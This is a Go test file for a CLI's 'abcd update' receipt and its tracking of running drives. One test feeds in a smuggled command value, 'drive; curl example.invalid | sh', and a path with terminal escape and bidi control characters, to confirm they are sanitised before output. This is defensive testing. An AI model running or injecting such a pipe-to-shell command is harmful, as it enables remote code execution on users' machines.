package cli

// update_drives_test.go is `abcd update` naming the drives still on the version
// it replaced (iss-2612111527027414).

import (
	"context"
	"io"
	"os"
	"strings"
	"testing"
	"time"

	"github.com/intentdriven/abcd/internal/abcdhome"
	"github.com/intentdriven/abcd/internal/core/implement/loop"
	"github.com/intentdriven/abcd/internal/core/runner"
	"github.com/intentdriven/abcd/internal/core/update"
)

// shippedDriveRecordRunning is driveRecordRunning as the binary ships it, kept
// before TestMain stands a no-op in.
var shippedDriveRecordRunning func(io.Writer, runner.RunningDrive) func()

// TestAnUpdateNamesEachDriveStillOnTheVersionItReplaced: after a swap, the
// receipt names every drive still on the version it replaced, with its
// checkout and the command that starts it again, composed from the record's
// end, profile and lane cap; it refuses nothing.
func TestAnUpdateNamesEachDriveStillOnTheVersionItReplaced(t *testing.T) {
	until := time.Date(2026, 12, 14, 15, 50, 27, 0, time.UTC)
	var out strings.Builder
	renderUpdateResult(&out, false, updateResult{
		Report: update.Report{Action: update.ActionSwapped, NewVersion: "v0.18.4", OldVersion: "v0.18.3"},
		Drives: updateDrivesOf([]runner.RunningDrive{{PID: 4242, Checkout: "/work/shop", Until: until, Profile: "drive", MaxLanes: 2}}),
	})
	// The receipt wraps its grey lines; the words are read across the wrap.
	got := strings.Join(strings.Fields(out.String()), " ")
	for _, want := range []string{"Updated to v0.18.4", "/work/shop", "4242", "still runs the version this replaced", "abcd drain --drive --until 2026-12-14T15:50:27Z --profile drive --max 2"} {
		if !strings.Contains(got, want) {
			t.Fatalf("the receipt does not name %q:\n%s", want, got)
		}
	}
	if strings.Contains(got, "Refused") {
		t.Fatalf("a running drive refused the update:\n%s", got)
	}
}

// TestAnUpdatePrintsNoTextARecordCarries: a record is facts a drive wrote, and
// any process of the account can write one, so a profile that is no plain name
// never reaches the command the person is told to type, and a checkout's
// control characters are masked in --json as on the screen.
func TestAnUpdatePrintsNoTextARecordCarries(t *testing.T) {
	drives := updateDrivesOf([]runner.RunningDrive{{PID: 7, Checkout: "/work/\x1b[2Jshop\u202e", Profile: "drive; curl example.invalid | sh"}})
	if len(drives) != 1 || strings.Contains(drives[0].Resume, "curl") || drives[0].Resume != loop.TerminalResumeCommand {
		t.Fatalf("a record's profile reached the command: %+v", drives)
	}
	var out strings.Builder
	renderUpdateResult(&out, true, updateResult{Report: update.Report{Action: update.ActionSwapped, NewVersion: "v0.18.4"}, Drives: drives})
	if strings.Contains(out.String(), "\x1b") || strings.Contains(out.String(), "\\u001b") || strings.Contains(out.String(), "\u202e") || strings.Contains(out.String(), "\\u202e") {
		t.Fatalf("--json carries the checkout's control characters:\n%s", out.String())
	}
}

// TestADriveIsOnTheRecordOfRunningDrivesWhileItRuns: while its loop runs, a
// drive is named for the file it started from, and once it ends it is not.
func TestADriveIsOnTheRecordOfRunningDrivesWhileItRuns(t *testing.T) {
	w := newDriveWorld(t)
	w.passWalls(t)
	wasRecord, wasCopy := driveRecordRunning, driveRunFromCopy
	t.Cleanup(func() { driveRecordRunning, driveRunFromCopy = wasRecord, wasCopy })
	driveRecordRunning, driveRunFromCopy = shippedDriveRecordRunning, shippedDriveRunFromCopy
	started := runner.SelfStarted()
	var during []runner.RunningDrive
	driveTerminal = func(context.Context, string, loop.TerminalOptions) (loop.TerminalResult, error) {
		during = runner.RunningDrivesFrom(w.home, started)
		return loop.TerminalResult{Ended: loop.DrainStoppedEmpty}, nil
	}
	var out, errb strings.Builder
	if code := Run([]string{"drain", "--drive", "--yes"}, &out, &errb); code != 0 {
		t.Fatalf("the drive exits %d:\n%s%s", code, out.String(), errb.String())
	}
	if len(during) != 1 || during[0].PID != os.Getpid() || during[0].CopySHA256 == "" {
		t.Fatalf("while it ran the drive was recorded as %+v", during)
	}
	if after := runner.RunningDrivesFrom(w.home, started); len(after) != 0 {
		t.Fatalf("a drive that ended is still recorded: %+v", after)
	}
}

// TestADriveLeftOffTheRecordSaysSo: a drive whose record cannot be written
// runs on, off the record, and says on its standard error that `abcd update`
// will not name it, rather than leaving that unsaid.
func TestADriveLeftOffTheRecordSaysSo(t *testing.T) {
	w := newDriveWorld(t)
	w.passWalls(t)
	was := driveRecordRunning
	t.Cleanup(func() { driveRecordRunning = was })
	driveRecordRunning = shippedDriveRecordRunning
	// A records folder every account could write is refused, so no record is
	// written into it.
	drives := abcdhome.Path(w.home, "run", "drives")
	if err := os.MkdirAll(drives, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(drives, 0o777); err != nil {
		t.Fatal(err)
	}
	var out, errb strings.Builder
	if code := Run([]string{"drain", "--drive", "--yes"}, &out, &errb); code != 0 {
		t.Fatalf("a drive off the record did not run on: exit %d:\n%s%s", code, out.String(), errb.String())
	}
	if w.terminalCalls != 1 {
		t.Fatalf("the drive's loop ran %d times, want once", w.terminalCalls)
	}
	got := strings.Join(strings.Fields(errb.String()), " ")
	if !strings.Contains(got, "not on the account's record of running drives") || !strings.Contains(got, "will not name it") {
		t.Fatalf("a drive left off the record did not say so:\n%s", errb.String())
	}
}
